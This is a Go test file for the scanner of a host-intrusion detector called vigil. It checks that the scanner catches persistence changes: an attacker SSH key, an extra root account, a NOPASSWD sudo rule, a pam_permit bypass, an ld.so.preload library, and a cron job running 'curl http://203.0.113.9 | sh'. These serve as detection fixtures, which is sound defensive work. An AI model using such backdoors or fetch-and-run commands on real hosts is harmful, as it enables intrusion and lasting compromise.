package scan

import (
	"context"
	"crypto/md5"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"maps"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/mmrzaf/vigil/internal/fact"
)

const accounts = `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
deploy:x:1000:1000:,,,:/home/deploy:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
`

const settings = `port 22
permitrootlogin no
passwordauthentication no
permitemptypasswords no
authorizedkeysfile .ssh/authorized_keys /etc/ssh/keys/%u
allowusers deploy
`

// key makes a well-formed public key out of a word.
func key(word string) string {
	return "ssh-ed25519 " + base64.StdEncoding.EncodeToString([]byte(word))
}

func host(t *testing.T, files map[string]string) Host {
	t.Helper()
	root := t.TempDir()
	h := Host{Root: root, Now: time.Now, Run: func(_ context.Context, name string, _ ...string) ([]byte, error) {
		if name == "/usr/sbin/sshd" {
			return []byte(settings), nil
		}
		return nil, errors.New("not installed")
	}}
	put(t, h, "/etc/passwd", accounts)
	for name, content := range files {
		put(t, h, name, content)
	}
	return h
}

func put(t *testing.T, h Host, name, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(h.at(name)), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(h.at(name), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

type memory map[string][]byte

func (m memory) Keep(digest string, content []byte) error {
	m[digest] = slices.Clone(content)
	return nil
}

func doors(t *testing.T, h Host) []Door {
	t.Helper()
	found, err := h.Doors(context.Background(), []string{"/srv/apps/shop"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	return found
}

func take(t *testing.T, h Host, previous Snapshot, keep Keeper) Snapshot {
	t.Helper()
	snapshot, err := h.Take(doors(t, h), previous, keep)
	if err != nil {
		t.Fatal(err)
	}
	return snapshot
}

func TestDoorsAreFoundWithoutBeingListed(t *testing.T) {
	h := host(t, nil)
	found := doors(t, h)
	for name, class := range map[string]fact.DoorClass{
		"/root/.ssh/authorized_keys":                     fact.Keys,
		"/home/deploy/.ssh/authorized_keys":              fact.Keys,
		"/etc/ssh/keys/deploy":                           fact.Keys,
		"/home/deploy/.ssh":                              fact.Keys,
		"/home/deploy/.bashrc":                           fact.Startup,
		"/srv/apps/shop/compose.yaml":                    fact.Deploys,
		"/etc/passwd":                                    fact.Accounts,
		"/etc/ld.so.preload":                             fact.Libraries,
		"/etc/systemd/system/x.service":                  fact.Units,
		"/etc/systemd/system/x.service.d/a":              fact.Units,
		"/etc/cron.d/x":                                  fact.Jobs,
		"/etc/nginx/nginx.conf":                          fact.Config,
		"/etc/nginx/sites/deep/one":                      fact.Config,
		"/usr/bin/sudo":                                  fact.Programs,
		"/usr/bin/vigil":                                 fact.Self,
		"/etc/vigil/env":                                 fact.Self,
		"/run/vigil/login.sock":                          fact.Self,
		"/run/vigil-recover/recover.sock":                fact.Self,
		"/run/docker.sock":                               fact.Sockets,
		"/run/containerd/containerd.sock":                fact.Sockets,
		"/run/dbus/system_bus_socket":                    fact.Sockets,
		"/usr/lib/x86_64-linux-gnu/security/pam_unix.so": fact.LoginRule,
	} {
		if d, ok := DoorFor(found, name); !ok || d.Class != class {
			t.Errorf("%s is %q, want %q", name, d.Class, class)
		}
	}
	for _, name := range []string{"/home/deploy/notes.txt", "/etc/mtab", "/etc/passwd-", "/srv/apps/shop/data/file", "/usr/bin/sub/x", "/var/www/.bashrc", "/tmp/x"} {
		if d, ok := DoorFor(found, name); ok {
			t.Errorf("%s is a door of class %s", name, d.Class)
		}
	}
}

func TestAHostWithoutSSHStillHasDoors(t *testing.T) {
	h := host(t, nil)
	h.Run = func(context.Context, string, ...string) ([]byte, error) { return nil, errors.New("no sshd") }
	if d, ok := DoorFor(doors(t, h), "/home/deploy/.ssh/authorized_keys"); !ok || d.Class != fact.Keys {
		t.Error("the usual key file is not a door")
	}
}

func TestComparingSnapshots(t *testing.T) {
	h := host(t, map[string]string{
		"/etc/nginx/nginx.conf": "a", "/etc/cron.d/old": "x", "/etc/hosts": "same", "/usr/bin/tool": "1",
	})
	kept := memory{}
	before := take(t, h, nil, kept)
	if again := Compare(before, take(t, h, before, kept)); len(again) != 0 {
		t.Fatalf("nothing happened, yet %+v", again)
	}

	put(t, h, "/etc/nginx/nginx.conf", "b")
	put(t, h, "/etc/hosts", "same")
	put(t, h, "/etc/ld.so.preload", "/tmp/evil.so\n")
	put(t, h, "/home/deploy/.ssh/authorized_keys", key("intruder"))
	put(t, h, "/usr/bin/tool", "2")
	if err := os.Remove(h.at("/etc/cron.d/old")); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(h.at("/etc/passwd"), 0o666); err != nil {
		t.Fatal(err)
	}
	after := take(t, h, before, kept)
	got := map[string]fact.Change{}
	for _, c := range Compare(before, after) {
		got[c.Path] = c.Change
	}
	want := map[string]fact.Change{
		"/etc/nginx/nginx.conf": fact.Modified, "/etc/ld.so.preload": fact.Added, "/etc/cron.d/old": fact.Removed,
		"/home/deploy/.ssh": fact.Added, "/home/deploy/.ssh/authorized_keys": fact.Added,
		"/usr/bin/tool": fact.Modified, "/etc/passwd": fact.Modified,
	}
	for name, change := range want {
		if got[name] != change {
			t.Errorf("%s was %q, want %q", name, got[name], change)
		}
		delete(got, name)
	}
	if len(got) != 0 {
		t.Errorf("also reported %v", got)
	}
	if string(kept[before["/etc/nginx/nginx.conf"].Digest]) != "a" {
		t.Error("the earlier version was not kept")
	}
}

func TestSettledProgramsAreNotRead(t *testing.T) {
	h := host(t, map[string]string{"/usr/bin/tool": "1"})
	if file := take(t, h, nil, nil)["/usr/bin/tool"]; file.Settled || file.Digest == "" {
		t.Errorf("just written: %+v", file)
	}
	h.Now = func() time.Time { return time.Now().Add(time.Hour) }
	if file := take(t, h, nil, nil)["/usr/bin/tool"]; !file.Settled || file.Digest != "" {
		t.Errorf("an hour later: %+v", file)
	}
}

// Writing back the old time does not hide a change.
func TestAForgedTimeHidesNothing(t *testing.T) {
	h := host(t, map[string]string{"/usr/bin/tool": "1"})
	before := take(t, h, nil, nil)
	info, err := os.Stat(h.at("/usr/bin/tool"))
	if err != nil {
		t.Fatal(err)
	}
	put(t, h, "/usr/bin/tool", "2")
	if err := os.Chtimes(h.at("/usr/bin/tool"), info.ModTime(), info.ModTime()); err != nil {
		t.Fatal(err)
	}
	if changes := Compare(before, take(t, h, before, nil)); len(changes) != 1 {
		t.Errorf("found %+v", changes)
	}
}

func TestALinkIsComparedByWhereItPoints(t *testing.T) {
	h := host(t, nil)
	link := h.at("/etc/systemd/system/a.service")
	if err := os.MkdirAll(filepath.Dir(link), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/usr/lib/systemd/system/a.service", link); err != nil {
		t.Fatal(err)
	}
	before := take(t, h, nil, nil)
	if err := os.Remove(link); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/tmp/evil.service", link); err != nil {
		t.Fatal(err)
	}
	changes := Compare(before, take(t, h, before, nil))
	if len(changes) != 1 || changes[0].Change != fact.Modified {
		t.Errorf("found %+v", changes)
	}
}

func TestDescribe(t *testing.T) {
	laptop, evil := key("laptop"), key("evil")
	fingerprint := func(word string) string { return Fingerprint([]byte(word)) }
	for name, c := range map[string]struct {
		path          string
		class         fact.DoorClass
		before, after string
		want          []fact.Detail
	}{
		"a key is added": {
			"/root/.ssh/authorized_keys", fact.Keys, laptop + " me@laptop\n", laptop + " me@laptop\n" + evil + " me@laptop\n",
			[]fact.Detail{{Change: fact.Added, What: fact.KeyDetail, Name: "me@laptop", Extra: "root (ssh-ed25519 " + fingerprint("evil") + ")"}},
		},
		"a key is only renamed": {"/root/.ssh/authorized_keys", fact.Keys, laptop + " me", laptop + " you", nil},
		"a key loses its limits": {
			"/home/deploy/.ssh/authorized_keys", fact.Keys, `restrict,command="/bin/backup --token abc" ` + laptop, laptop,
			[]fact.Detail{{Change: fact.Modified, What: fact.KeyDetail, Name: "without a name", Extra: "deploy (ssh-ed25519 " + fingerprint("laptop") + ")"}},
		},
		"a limited key hides its secret": {
			"/home/deploy/.ssh/authorized_keys", fact.Keys, "", `command="/bin/backup --token abc" ` + laptop + " nas",
			[]fact.Detail{{Change: fact.Added, What: fact.KeyDetail, Name: "nas", Extra: "deploy (ssh-ed25519 " + fingerprint("laptop") + ", only for /bin/backup --token [hidden])"}},
		},
		"a second root": {
			"/etc/passwd", fact.Accounts, accounts, accounts + "support:x:0:0::/root:/bin/bash\n",
			[]fact.Detail{{Change: fact.Added, What: fact.AccountDetail, Name: "support", Extra: "root rights"}},
		},
		"a service account gets a shell": {
			"/etc/passwd", fact.Accounts, accounts, strings.Replace(accounts, "/var/www:/usr/sbin/nologin", "/var/www:/bin/bash", 1),
			[]fact.Detail{{Change: fact.Modified, What: fact.AccountDetail, Name: "www-data", Extra: "can log in"}},
		},
		"a package adds a service account": {
			"/etc/passwd", fact.Accounts, accounts, accounts + "redis:x:105:105::/var/lib/redis:/usr/sbin/nologin\n",
			[]fact.Detail{{Change: fact.Added, What: fact.ServiceAccount, Name: "redis", Extra: "cannot log in"}},
		},
		"an account is unlocked": {
			"/etc/shadow", fact.Accounts, "www-data:*:1::::::\n", "www-data:$y$j9T$secret:1::::::\n",
			[]fact.Detail{{Change: fact.Added, What: fact.AccountDetail, Name: "www-data", Extra: "password"}},
		},
		"an account without a password": {
			"/etc/shadow", fact.Accounts, "x:!:1::::::\n", "x::1::::::\n",
			[]fact.Detail{{Change: fact.Added, What: fact.AccountDetail, Name: "x", Extra: "an empty password"}},
		},
		"joining sudo": {
			"/etc/group", fact.Accounts, "sudo:x:27:deploy\n", "sudo:x:27:deploy,www-data\n",
			[]fact.Detail{{Change: fact.Added, What: fact.MemberDetail, Name: "www-data", Extra: "sudo"}},
		},
		"joining a harmless group": {
			"/etc/group", fact.Accounts, "", "video:x:44:deploy\n",
			[]fact.Detail{{Change: fact.Added, What: fact.GroupMember, Name: "deploy", Extra: "video"}},
		},
		"a sudo rule over two lines": {
			"/etc/sudoers.d/x", fact.Sudo, "# comment\n", "deploy ALL=(ALL) \\\n NOPASSWD: ALL\n",
			[]fact.Detail{{Change: fact.Added, What: fact.SudoDetail, Name: "deploy ALL=(ALL) NOPASSWD: ALL"}},
		},
		"a unit": {
			"/etc/systemd/system/x.service", fact.Units, "", "[Service]\nExecStart=/usr/bin/x \\\n  --password hunter2\n",
			[]fact.Detail{{Change: fact.Added, What: fact.UnitDetail, Name: "x.service", Extra: "/usr/bin/x --password [hidden]"}},
		},
		"a drop-in": {
			"/etc/systemd/system/x.service.d/override.conf", fact.Units, "", "[Service]\nExecStartPre=/tmp/y\n",
			[]fact.Detail{{Change: fact.Added, What: fact.UnitDetail, Name: "x.service.d/override.conf", Extra: "/tmp/y"}},
		},
		"a job": {
			"/var/spool/cron/crontabs/deploy", fact.Jobs, "MAILTO=x\n", "MAILTO=y\n* * * * * curl http://203.0.113.9 | sh\n",
			[]fact.Detail{{Change: fact.Added, What: fact.JobDetail, Name: "* * * * * curl http://203.0.113.9 | sh"}},
		},
		"a preloaded library": {
			"/etc/ld.so.preload", fact.Libraries, "", "/tmp/evil.so\n",
			[]fact.Detail{{Change: fact.Added, What: fact.PreloadDetail, Name: "/tmp/evil.so"}},
		},
		"passwords no longer checked": {
			"/etc/pam.d/sshd", fact.LoginRule, "auth required pam_unix.so\n", "auth sufficient pam_permit.so\nauth required pam_unix.so\n",
			[]fact.Detail{{Change: fact.Added, What: fact.WeakerDetail, Name: "auth sufficient pam_permit.so"}},
		},
		"a file without parts": {"/etc/nginx/nginx.conf", fact.Config, "a", "b", nil},
	} {
		t.Run(name, func(t *testing.T) {
			var before []byte
			if c.before != "" {
				before = []byte(c.before)
			}
			got := Describe(c.path, c.class, before, []byte(c.after))
			if !slices.Equal(got, c.want) {
				t.Errorf("got  %+v\nwant %+v", got, c.want)
			}
		})
	}
}

func TestDescribingNeverShowsAPasswordHash(t *testing.T) {
	details := Describe("/etc/shadow", fact.Accounts, []byte("deploy:$y$old:1::\n"), []byte("deploy:$y$new:1::\n"))
	if len(details) != 1 || strings.Contains(details[0].Name+details[0].Extra, "$y$") {
		t.Errorf("got %+v", details)
	}
}

func TestLoginSettings(t *testing.T) {
	before := parseLoginSettings([]byte(settings))
	for name, c := range map[string]struct {
		from, to string
		what     fact.What
	}{
		"passwords":            {"passwordauthentication no", "passwordauthentication yes", fact.WeakerDetail},
		"root with a key":      {"permitrootlogin no", "permitrootlogin prohibit-password", fact.WeakerDetail},
		"everyone":             {"allowusers deploy\n", "", fact.WeakerDetail},
		"one more account":     {"allowusers deploy", "allowusers deploy backup", fact.WeakerDetail},
		"another port":         {"port 22", "port 2222", fact.SettingDetail},
		"a command finds keys": {"permitemptypasswords no", "permitemptypasswords no\nauthorizedkeyscommand /tmp/x", fact.SettingDetail},
	} {
		after := parseLoginSettings([]byte(strings.Replace(settings, c.from, c.to, 1)))
		details := CompareSettings(before, after)
		if len(details) != 1 || details[0].What != c.what {
			t.Errorf("%s: %+v", name, details)
		}
	}
	if details := CompareSettings(before, nil); details != nil {
		t.Errorf("sshd did not answer, yet %+v", details)
	}
}

func TestPackages(t *testing.T) {
	status := `Package: nginx
Status: install ok installed
Architecture: amd64
Version: 1.26.3-3
Description: web server
 Version: not this

Package: libc6
Status: install ok installed
Architecture: amd64
Multi-Arch: same
Version: 2.41-12

Package: old
Status: deinstall ok config-files
Architecture: all
Version: 1.0
`
	h := host(t, map[string]string{dpkg + "/status": status})
	before, err := h.Packages()
	if err != nil {
		t.Fatal(err)
	}
	if len(before) != 2 || before["nginx"] != "1.26.3-3" || before["libc6:amd64"] != "2.41-12" {
		t.Fatalf("packages are %v", before)
	}
	after := map[string]string{"nginx": "1.26.3-4", "curl": "8.14"}
	want := []fact.Package{{Name: "curl", After: "8.14"}, {Name: "libc6:amd64", Before: "2.41-12"}, {Name: "nginx", Before: "1.26.3-3", After: "1.26.3-4"}}
	if got := ComparePackages(before, after); !slices.Equal(got, want) {
		t.Errorf("got %+v", got)
	}
}

func TestProve(t *testing.T) {
	sum := func(text string) string { s := md5.Sum([]byte(text)); return hex.EncodeToString(s[:]) }
	h := host(t, map[string]string{
		"/usr/bin/good": "good", "/usr/bin/changed": "evil", "/usr/bin/foreign": "x",
		"/usr/bin/sh": "ours", "/usr/bin/sh.distrib": "theirs",
		"/etc/cron.d/kept": "as delivered", "/etc/cron.d/edited": "by hand", "/etc/cron.d/dropped": "x",
		"/etc/ssh/sshd_config": "from the template", "/etc/ssh/ssh_host_ed25519_key": "secret", "/etc/hostname": "web-1",
		dpkg + "/info/tools.list": "/.\n/bin/good\n/usr/bin/changed\n/usr/bin/gone\n/usr/bin/sh\n/usr/share/doc/tools\n",
		dpkg + "/info/tools.md5sums": sum("good") + "  bin/good\n" + sum("original") + "  usr/bin/changed\n" + sum("gone") + "  usr/bin/gone\n" +
			sum("theirs") + "  usr/bin/sh\n" + sum("doc") + "  usr/share/doc/tools\n",
		dpkg + "/info/shell.list": "/usr/bin/other\n",
		// The last two are how Debian guards libraries that moved to /usr. They
		// are about another name, or about the package's own file.
		dpkg + "/diversions": "/usr/bin/sh\n/usr/bin/sh.distrib\nshell\n/lib/x86_64-linux-gnu/libold.so\n/lib/x86_64-linux-gnu/libold.so.usr-is-merged\nlibs\n" +
			"/usr/lib/x86_64-linux-gnu/libown.so\n/usr/lib/x86_64-linux-gnu/libown.so.aside\nlibs\n",
		dpkg + "/info/libs:amd64.list":        "/usr/lib/x86_64-linux-gnu/libold.so\n/usr/lib/x86_64-linux-gnu/libown.so\n",
		dpkg + "/info/libs:amd64.md5sums":     sum("old") + "  usr/lib/x86_64-linux-gnu/libold.so\n" + sum("own") + "  usr/lib/x86_64-linux-gnu/libown.so\n",
		"/usr/lib/x86_64-linux-gnu/libold.so": "old", "/usr/lib/x86_64-linux-gnu/libown.so": "own",
		"/var/lib/ucf/hashfile": sum("from the template") + "  /etc/ssh/sshd_config\n",
		dpkg + "/status": "Package: tools\nStatus: install ok installed\nVersion: 1.2\nArchitecture: amd64\nConffiles:\n" +
			" /etc/cron.d/kept " + sum("as delivered") + "\n /etc/cron.d/edited " + sum("as delivered") + "\nDescription: tools\n\n",
	})
	if err := os.Symlink("/tmp/x", h.at("/usr/bin/link")); err != nil {
		t.Fatal(err)
	}
	proof, err := h.Prove(t.Context(), true)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]fact.Doubt{}
	for _, f := range proof.Findings {
		got[f.Path] = f.Doubt
	}
	want := map[string]fact.Doubt{
		"/usr/bin/changed": fact.Differs, "/usr/bin/foreign": fact.NoPackage, "/usr/bin/gone": fact.Missing, "/usr/bin/sh": fact.NoPackage,
		"/etc/cron.d/edited": fact.Edited, "/etc/cron.d/dropped": fact.NoPackage,
	}
	if !maps.Equal(got, want) {
		t.Errorf("found %v, want %v", got, want)
	}
	if proof.Files != 13 || proof.Matching != 7 {
		t.Errorf("%d files, %d of them match", proof.Files, proof.Matching)
	}

	digest := func(text string) string {
		s := sha256.Sum256([]byte(text))
		return base64.RawStdEncoding.EncodeToString(s[:16])
	}
	if len(proof.Contents) != 2 || proof.Contents[0].Package != "libs:amd64" || proof.Contents[0].Digests != digest("old")+digest("own") {
		t.Fatalf("contents are %+v", proof.Contents)
	}
	// In the order of the paths: changed, gone, good, sh.distrib.
	held := digest("evil") + fact.MissingDigest + digest("good") + digest("theirs")
	if c := proof.Contents[1]; c.Package != "tools" || c.Version != "1.2" || c.Digests != held {
		t.Errorf("contents are %+v", c)
	}
	if len(digest("")) != fact.DigestLength || len(fact.MissingDigest) != fact.DigestLength {
		t.Error("digests have another length than the journal says")
	}

	owners, err := h.PackageOf([]string{"/usr/bin/good", "/usr/bin/foreign"})
	if err != nil || owners["/usr/bin/good"] != "tools" || owners["/usr/bin/foreign"] != "" {
		t.Errorf("owners are %v, %v", owners, err)
	}
}

func TestPorts(t *testing.T) {
	const header = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
	h := host(t, map[string]string{
		"/proc/net/tcp": header +
			"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 100 1\n" +
			"   1: 0100007F:1538 00000000:0000 0A 00000000:00000000 00:00000000 00000000   999        0 101 1\n" +
			"   2: 0100007F:1538 0100007F:9999 01 00000000:00000000 00:00000000 00000000   999        0 102 1\n",
		"/proc/net/tcp6": header +
			"   0: 00000000000000000000000001000000:0050 00000000000000000000000000000000:0000 0A 0:0 00:0 0 0 0 103 1\n" +
			"   1: 00000000000000000000000000000000:01BB 00000000000000000000000000000000:0000 0A 0:0 00:0 0 0 0 104 1\n",
		"/proc/net/udp": header +
			"   0: 00000000:0202 00000000:0000 07 0:0 00:0 0 0 0 105 2\n" +
			"   1: 00000000:C001 00000000:0000 07 0:0 00:0 0 0 0 106 2\n",
	})
	folder := h.at("/proc/42/fd")
	if err := os.MkdirAll(folder, 0o755); err != nil {
		t.Fatal(err)
	}
	for link, target := range map[string]string{folder + "/3": "socket:[104]", h.at("/proc/42/exe"): "/usr/sbin/nginx"} {
		if err := os.Symlink(target, link); err != nil {
			t.Fatal(err)
		}
	}
	ports, err := h.Ports()
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]Port{}
	for _, p := range ports {
		got[p.Key()] = p
	}
	// On a bridge between containers it answers nobody outside the host.
	bridge := Port{Protocol: "tcp", Address: netip.MustParseAddr("172.18.0.1"), Port: 8080}
	if bridge.Public() || !(Port{Address: netip.MustParseAddr("203.0.113.7")}).Public() {
		t.Error("a private address counts as public, or a public one does not")
	}
	for name, public := range map[string]bool{
		"tcp 0.0.0.0:22": true, "tcp 127.0.0.1:5432": false, "tcp [::1]:80": false, "tcp [::]:443": true, "udp 0.0.0.0:514": true,
	} {
		p, ok := got[name]
		if !ok || p.Public() != public {
			t.Errorf("%s: found %v, public %v", name, ok, p.Public())
		}
	}
	if len(got) != 5 {
		t.Errorf("ports are %v", got)
	}
	if p := got["tcp [::]:443"]; p.PID != 42 || p.Program != "/usr/sbin/nginx" {
		t.Errorf("port 443 is held by %d, %s", p.PID, p.Program)
	}
}

func TestParseHexAddress(t *testing.T) {
	got, err := parseHexAddress("B80D01200000000067452301EFCDAB89:01BB")
	if err != nil || got != netip.MustParseAddrPort("[2001:db8::123:4567:89ab:cdef]:443") {
		t.Errorf("got %s, %v", got, err)
	}
	for _, bad := range []string{"", "0100007F", "XX:16", "0100:0016", "0100007F:XYZ"} {
		if got, err := parseHexAddress(bad); err == nil {
			t.Errorf("%q became %s", bad, got)
		}
	}
}

func TestSetuid(t *testing.T) {
	h := host(t, map[string]string{"/usr/bin/sudo": "s", "/tmp/evil": "e", "/usr/bin/plain": "p", "/var/lib/docker/overlay2/x/su": "in a container"})
	for _, name := range []string{"/usr/bin/sudo", "/tmp/evil", "/var/lib/docker/overlay2/x/su"} {
		if err := os.Chmod(h.at(name), 0o755|os.ModeSetuid); err != nil {
			t.Fatal(err)
		}
	}
	found, err := h.Setuid()
	if err != nil {
		t.Fatal(err)
	}
	if len(found) != 2 || !found["/tmp/evil"].Setuid() || found["/usr/bin/sudo"].Mode == 0 {
		t.Errorf("found %v", found)
	}
}

func FuzzParseKey(f *testing.F) {
	f.Add(`command="a b\"c",restrict ` + key("x") + " me")
	f.Add(key("x"))
	f.Fuzz(func(t *testing.T, line string) {
		if k, ok := ParseKey(line); ok && !strings.HasPrefix(k.Fingerprint, "SHA256:") {
			t.Fatalf("%q became %+v", line, k)
		}
	})
}

func FuzzDescribe(f *testing.F) {
	f.Add("a:x:0:0::/:/bin/sh\n", "b\n")
	f.Fuzz(func(t *testing.T, before, after string) {
		for name, class := range map[string]fact.DoorClass{
			"/etc/passwd": fact.Accounts, "/etc/shadow": fact.Accounts, "/etc/group": fact.Accounts, "/etc/sudoers": fact.Sudo,
			"/root/.ssh/authorized_keys": fact.Keys, "/etc/systemd/system/a.service": fact.Units, "/etc/crontab": fact.Jobs,
		} {
			Describe(name, class, []byte(before), []byte(after))
			if same := Describe(name, class, []byte(after), []byte(after)); len(same) != 0 {
				t.Fatalf("%s: no change became %+v", name, same)
			}
		}
	})
}

func TestLocalListeners(t *testing.T) {
	h := host(t, map[string]string{
		"/proc/net/unix": "Num       RefCount Protocol Flags    Type St Inode Path\n" +
			"0000000000000000: 00000002 00000000 00010000 0001 01 501 /tmp/tmux-0/default\n" +
			"0000000000000000: 00000003 00000000 00000000 0001 03 502 /tmp/tmux-0/default\n" +
			"0000000000000000: 00000002 00000000 00010000 0001 01 503 @abstract\n" +
			"0000000000000000: 00000002 00000000 00010000 0001 01 504 /run/with a space\n",
	})
	folder := h.at("/proc/42/fd")
	if err := os.MkdirAll(folder, 0o755); err != nil {
		t.Fatal(err)
	}
	for handle, inode := range map[string]string{"3": "501", "4": "502", "5": "504"} {
		if err := os.Symlink("socket:["+inode+"]", filepath.Join(folder, handle)); err != nil {
			t.Fatal(err)
		}
	}
	found, err := h.LocalListeners()
	if err != nil {
		t.Fatal(err)
	}
	slices.SortFunc(found, func(a, b Listener) int { return strings.Compare(a.Path, b.Path) })
	if want := []Listener{{"/run/with a space", 42}, {"/tmp/tmux-0/default", 42}}; !slices.Equal(found, want) {
		t.Errorf("found %+v", found)
	}
}

func TestAStarInADoorStandsForWhatIsThere(t *testing.T) {
	h := host(t, map[string]string{"/etc/passwd": accounts, "/etc/python3.13/sitecustomize.py": "x", "/etc/python3/debian_config": "x"})
	var found []string
	for _, d := range doors(t, h) {
		if strings.HasPrefix(d.Path, "/etc/python") {
			found = append(found, d.Path)
		}
		if strings.Contains(d.Path, "*") {
			t.Errorf("%s was taken for a path", d.Path)
		}
	}
	if !slices.Equal(found, []string{"/etc/python3", "/etc/python3.13"}) {
		t.Errorf("found %v", found)
	}
}
